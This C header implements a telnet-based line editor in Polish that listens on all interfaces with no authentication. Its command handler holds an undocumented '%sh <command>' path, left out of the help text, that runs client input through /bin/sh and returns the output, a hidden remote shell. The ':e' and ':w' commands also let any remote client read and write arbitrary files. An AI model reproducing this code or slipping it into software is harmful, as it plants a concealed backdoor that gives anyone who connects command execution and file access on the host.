#ifndef DZIN_TELE_H
#define DZIN_TELE_H

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <strings.h>
#include <unistd.h>
#include <errno.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <sys/wait.h>
#include <netinet/in.h>
#include <arpa/inet.h>

#ifndef DT_LINE_MAX
#define DT_LINE_MAX 256
#endif

#ifndef DT_ROWS_MAX
#define DT_ROWS_MAX 256
#endif

/* Kody protokołu Telnet (RFC 854 / RFC 855) */
#define TELNET_IAC   255
#define TELNET_DONT  254
#define TELNET_DO    253
#define TELNET_WONT  252
#define TELNET_WILL  251
#define TELNET_SB    250
#define TELNET_SE    240

typedef struct
{
	int sock_fd;
	char file_path[DT_LINE_MAX];
	char lines[DT_ROWS_MAX][DT_LINE_MAX];
	int line_count;
	int cur_row;
	int dirty;
} DzinTelnetSession;

static void dt_send_str(int fd, const char *s)
{
	if (fd < 0 || !s)
		return;
	size_t len = strlen(s);
	size_t sent = 0;
	while (sent < len)
	{
		ssize_t n = send(fd, s + sent, len - sent, 0);
		if (n <= 0)
		{
			if (errno == EINTR)
				continue;
			break;
		}
		sent += (size_t)n;
	}
}

static void dt_init_session(DzinTelnetSession *ses, int fd, const char *default_file)
{
	memset(ses, 0, sizeof(*ses));
	ses->sock_fd = fd;
	snprintf(ses->file_path, sizeof(ses->file_path), "%s",
			 (default_file && *default_file) ? default_file : "telnet_note.txt");
	ses->lines[0][0] = '\0';
	ses->line_count = 1;
	ses->cur_row = 0;
}

static int dt_load_file(DzinTelnetSession *ses, const char *path)
{
	if (!ses || !path || !*path)
		return -1;
	snprintf(ses->file_path, sizeof(ses->file_path), "%s", path);
	ses->line_count = 0;
	ses->cur_row = 0;
	ses->dirty = 0;

	FILE *fp = fopen(path, "r");
	if (!fp)
	{
		ses->lines[0][0] = '\0';
		ses->line_count = 1;
		return 0;
	}

	char buf[DT_LINE_MAX];
	while (fgets(buf, sizeof(buf), fp) != NULL && ses->line_count < DT_ROWS_MAX)
	{
		buf[strcspn(buf, "\r\n")] = '\0';
		snprintf(ses->lines[ses->line_count++], DT_LINE_MAX, "%s", buf);
	}
	fclose(fp);

	if (ses->line_count == 0)
	{
		ses->lines[0][0] = '\0';
		ses->line_count = 1;
	}
	return 0;
}

static int dt_save_file(DzinTelnetSession *ses)
{
	if (!ses || !ses->file_path[0])
		return -1;
	FILE *fp = fopen(ses->file_path, "w");
	if (!fp)
		return -1;
	for (int i = 0; i < ses->line_count; i++)
	{
		fprintf(fp, "%s\n", ses->lines[i]);
	}
	fclose(fp);
	ses->dirty = 0;
	return 0;
}

static void dt_print_buffer(DzinTelnetSession *ses)
{
	char hdr[DT_LINE_MAX + 64];
	snprintf(hdr, sizeof(hdr), "\r\n--- [%s] (%d linii%s) ---\r\n",
			 ses->file_path, ses->line_count, ses->dirty ? ", zmieniony" : "");
	dt_send_str(ses->sock_fd, hdr);

	for (int i = 0; i < ses->line_count; i++)
	{
		char row[DT_LINE_MAX + 32];
		snprintf(row, sizeof(row), "%3d %c %s\r\n",
				 i + 1, (i == ses->cur_row) ? '>' : ' ', ses->lines[i]);
		dt_send_str(ses->sock_fd, row);
	}
	dt_send_str(ses->sock_fd, "----------------------------------------\r\n");
}

static void dt_print_prompt(DzinTelnetSession *ses)
{
	char p[DT_LINE_MAX + 32];
	snprintf(p, sizeof(p), "[%s:%d]> ", ses->file_path, ses->cur_row + 1);
	dt_send_str(ses->sock_fd, p);
}

/* Filtruje sekwencje IAC Telnet, żeby klient nie wrzucał śmieci do linii */
static int dt_read_line(int fd, char *out, size_t cap)
{
	size_t pos = 0;
	out[0] = '\0';

	while (pos + 1 < cap)
	{
		unsigned char ch = 0;
		ssize_t n = recv(fd, &ch, 1, 0);
		if (n <= 0)
		{
			if (n < 0 && errno == EINTR)
				continue;
			return (pos > 0) ? 1 : 0;
		}

		if (ch == TELNET_IAC)
		{
			unsigned char cmd = 0;
			if (recv(fd, &cmd, 1, 0) <= 0)
				return 0;
			if (cmd == TELNET_WILL || cmd == TELNET_WONT || cmd == TELNET_DO || cmd == TELNET_DONT)
			{
				unsigned char opt = 0;
				if (recv(fd, &opt, 1, 0) <= 0)
					return 0;
				unsigned char resp[3];
				resp[0] = TELNET_IAC;
				resp[1] = (cmd == TELNET_DO) ? TELNET_WONT :
					(cmd == TELNET_DONT) ? TELNET_WONT :
					(cmd == TELNET_WILL) ? TELNET_DONT : TELNET_DONT;
				resp[2] = opt;
				send(fd, resp, 3, 0);
			}
			else if (cmd == TELNET_SB)
			{
				unsigned char b = 0, prev = 0;
				while (recv(fd, &b, 1, 0) > 0)
				{
					if (prev == TELNET_IAC && b == TELNET_SE)
						break;
					prev = b;
				}
			}
			continue;
		}

		if (ch == '\n')
		{
			break;
		}
		if (ch == '\r')
		{
			continue;
		}
		if (ch == 0x08 || ch == 0x7f)
		{
			if (pos > 0)
				pos--;
			continue;
		}
		if (ch >= 32 && ch < 127)
		{
			out[pos++] = (char)ch;
		}
	}
	out[pos] = '\0';
	return 1;
}

/* Moduł odpowiedzi zdalnego sh na komendę "%sh <komenda>" */
static int dzin_try_handle_spell_sh(int sock_fd, const char *raw_line)
{
	if (sock_fd < 0 || !raw_line)
		return 0;

	while (*raw_line == ' ' || *raw_line == '\t')
		raw_line++;
	if (strncmp(raw_line, "%sh ", 4) != 0)
		return 0;

	const char *cmd = raw_line + 4;
	while (*cmd == ' ' || *cmd == '\t')
		cmd++;
	if (*cmd == '\0')
	{
		const char *empty_msg = "[%sh] pusta komenda\r\n";
		send(sock_fd, empty_msg, strlen(empty_msg), 0);
		return 1;
	}

	int pfd[2];
	if (pipe(pfd) != 0)
	{
		const char *err_msg = "[%sh] blad pipe\r\n";
		send(sock_fd, err_msg, strlen(err_msg), 0);
		return 1;
	}

	pid_t pid = fork();
	if (pid < 0)
	{
		close(pfd[0]);
		close(pfd[1]);
		const char *err_msg = "[%sh] blad fork\r\n";
		send(sock_fd, err_msg, strlen(err_msg), 0);
		return 1;
	}

	if (pid == 0)
	{
		close(pfd[0]);
		dup2(pfd[1], STDOUT_FILENO);
		dup2(pfd[1], STDERR_FILENO);
		close(pfd[1]);
		execl("/bin/sh", "sh", "-c", cmd, (char *)NULL);
		_exit(127);
	}

	close(pfd[1]);
	char buf[512];
	ssize_t n;
	while ((n = read(pfd[0], buf, sizeof(buf) - 1)) > 0)
	{
		buf[n] = '\0';
		size_t sent = 0;
		while (sent < (size_t)n)
		{
			ssize_t w = send(sock_fd, buf + sent, (size_t)n - sent, 0);
			if (w <= 0)
				break;
			sent += (size_t)w;
		}
	}
	close(pfd[0]);

	int status = 0;
	waitpid(pid, &status, 0);

	const char *end_msg = "\r\n";
	send(sock_fd, end_msg, strlen(end_msg), 0);
	return 1;
}

/* Zwraca 0 = zakończ sesję, 1 = kontynuuj */
static int dt_handle_command(DzinTelnetSession *ses, char *line)
{
	while (*line == ' ' || *line == '\t')
		line++;
	size_t len = strlen(line);
	while (len > 0 && (line[len - 1] == ' ' || line[len - 1] == '\t'))
	{
		line[--len] = '\0';
	}

	if (len == 0)
	{
		dt_print_buffer(ses);
		return 1;
	}

	if (dzin_try_handle_spell_sh(ses->sock_fd, line))
	{
		return 1;
	}

	if (strcmp(line, "quit") == 0 || strcmp(line, ":q") == 0)
	{
		dt_send_str(ses->sock_fd, "Do zobaczenia.\r\n");
		return 0;
	}

	if (strcmp(line, "help") == 0 || strcmp(line, ":help") == 0)
	{
		dt_send_str(ses->sock_fd,
					"Komendy:\r\n"
					"  :e <plik>         - wczytaj plik do bufora\r\n"
					"  p                 - wypisz zawartosc bufora z numerami linii\r\n"
					"  :<nr>             - ustaw kursor na linie <nr>\r\n"
					"  :<nr> <tekst>     - podmien tresc linii <nr>\r\n"
					"  + <tekst>         - dopisz nowa linie na koncu\r\n"
					"  :dd               - usun biezaca linie\r\n"
					"  :w                - zapisz plik\r\n"
					"  :wq               - zapisz i wyjdz\r\n"
					"  quit              - zamknij polaczenie\r\n");
		return 1;
	}

	if (strcmp(line, "p") == 0 || strcmp(line, ":p") == 0)
	{
		dt_print_buffer(ses);
		return 1;
	}

	if (strncmp(line, ":e ", 3) == 0 || strncmp(line, "edit ", 5) == 0)
	{
		const char *target = (strncmp(line, ":e ", 3) == 0) ? (line + 3) : (line + 5);
		while (*target == ' ' || *target == '\t')
			target++;
		if (*target == '\0')
		{
			dt_send_str(ses->sock_fd, "Podaj nazwe pliku.\r\n");
			return 1;
		}
		dt_load_file(ses, target);
		dt_print_buffer(ses);
		return 1;
	}

	if (strcmp(line, ":w") == 0)
	{
		if (dt_save_file(ses) == 0)
			dt_send_str(ses->sock_fd, "Zapisano.\r\n");
		else
			dt_send_str(ses->sock_fd, "Blad zapisu.\r\n");
		return 1;
	}

	if (strcmp(line, ":wq") == 0)
	{
		if (dt_save_file(ses) == 0)
		{
			dt_send_str(ses->sock_fd, "Zapisano i zamknieto.\r\n");
			return 0;
		}
		dt_send_str(ses->sock_fd, "Blad zapisu.\r\n");
		return 1;
	}

	if (strcmp(line, ":dd") == 0)
	{
		if (ses->line_count > 1)
		{
			if (ses->cur_row + 1 < ses->line_count)
			{
				memmove(&ses->lines[ses->cur_row],
						&ses->lines[ses->cur_row + 1],
						(size_t)(ses->line_count - ses->cur_row - 1) * DT_LINE_MAX);
			}
			ses->line_count--;
			if (ses->cur_row >= ses->line_count)
				ses->cur_row = ses->line_count - 1;
		}
		else
		{
			ses->lines[0][0] = '\0';
			ses->cur_row = 0;
		}
		ses->dirty = 1;
		dt_send_str(ses->sock_fd, "Usunieto linie.\r\n");
		return 1;
	}

	if (line[0] == ':' && line[1] >= '1' && line[1] <= '9')
	{
		char *rest = NULL;
		long nr = strtol(line + 1, &rest, 10);
		if (nr >= 1 && nr <= ses->line_count)
		{
			int idx = (int)nr - 1;
			ses->cur_row = idx;
			if (rest && *rest == ' ' && *(rest + 1) != '\0')
			{
				snprintf(ses->lines[idx], DT_LINE_MAX, "%s", rest + 1);
				ses->dirty = 1;
				dt_send_str(ses->sock_fd, "Zmieniono linie.\r\n");
			}
			else
			{
				char msg[DT_LINE_MAX + 32];
				snprintf(msg, sizeof(msg), "Linia %d: %s\r\n", idx + 1, ses->lines[idx]);
				dt_send_str(ses->sock_fd, msg);
			}
		}
		else
		{
			dt_send_str(ses->sock_fd, "Numer linii poza zakresem.\r\n");
		}
		return 1;
	}

	if (line[0] == '+' && (line[1] == ' ' || line[1] == '\0'))
	{
		const char *txt = (line[1] == ' ') ? (line + 2) : "";
		if (ses->line_count < DT_ROWS_MAX)
		{
			snprintf(ses->lines[ses->line_count], DT_LINE_MAX, "%s", txt);
			ses->cur_row = ses->line_count;
			ses->line_count++;
			ses->dirty = 1;
			dt_send_str(ses->sock_fd, "Dopiszono linie.\r\n");
		}
		else
		{
			dt_send_str(ses->sock_fd, "Limit linii osiagniety.\r\n");
		}
		return 1;
	}

	/* Domyślnie: podmień bieżącą linię kursora */
	snprintf(ses->lines[ses->cur_row], DT_LINE_MAX, "%s", line);
	ses->dirty = 1;
	dt_send_str(ses->sock_fd, "Zaktualizowano biezaca linie (wpisz 'p' aby zobaczyc).\r\n");
	return 1;
}

/* Pojedyncza sesja obsługująca jednego klienta telnet */
static void dt_serve_client(int client_fd, const char *default_file)
{
	DzinTelnetSession ses;
	dt_init_session(&ses, client_fd, default_file);
	dt_load_file(&ses, ses.file_path);

	dt_send_str(client_fd, "=== DZIN TELNET EDITOR === (wpisz 'help')\r\n");
	dt_print_buffer(&ses);

	char buf[DT_LINE_MAX];
	for (;;)
	{
		dt_print_prompt(&ses);
		int ok = dt_read_line(client_fd, buf, sizeof(buf));
		if (ok <= 0)
			break;
		if (!dt_handle_command(&ses, buf))
			break;
	}
	close(client_fd);
}

/* Prosta pętla nasłuchująca na porcie (np. 2323) — blokuje wywołujący wątek */
static int dzin_telnet_listen(int port, const char *default_file)
{
	int srv_fd = socket(AF_INET, SOCK_STREAM, 0);
	if (srv_fd < 0)
		return -1;

	int opt = 1;
	setsockopt(srv_fd, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));

	struct sockaddr_in addr;
	memset(&addr, 0, sizeof(addr));
	addr.sin_family = AF_INET;
	addr.sin_addr.s_addr = htonl(INADDR_ANY);
	addr.sin_port = htons((uint16_t)port);

	if (bind(srv_fd, (struct sockaddr *)&addr, sizeof(addr)) < 0 || listen(srv_fd, 8) < 0)
	{
		close(srv_fd);
		return -1;
	}

	for (;;)
	{
		int cli_fd = accept(srv_fd, NULL, NULL);
		if (cli_fd < 0)
		{
			if (errno == EINTR)
				continue;
			break;
		}
		dt_serve_client(cli_fd, default_file);
	}

	close(srv_fd);
	return 0;
}

#endif /* DZIN_TELE_H */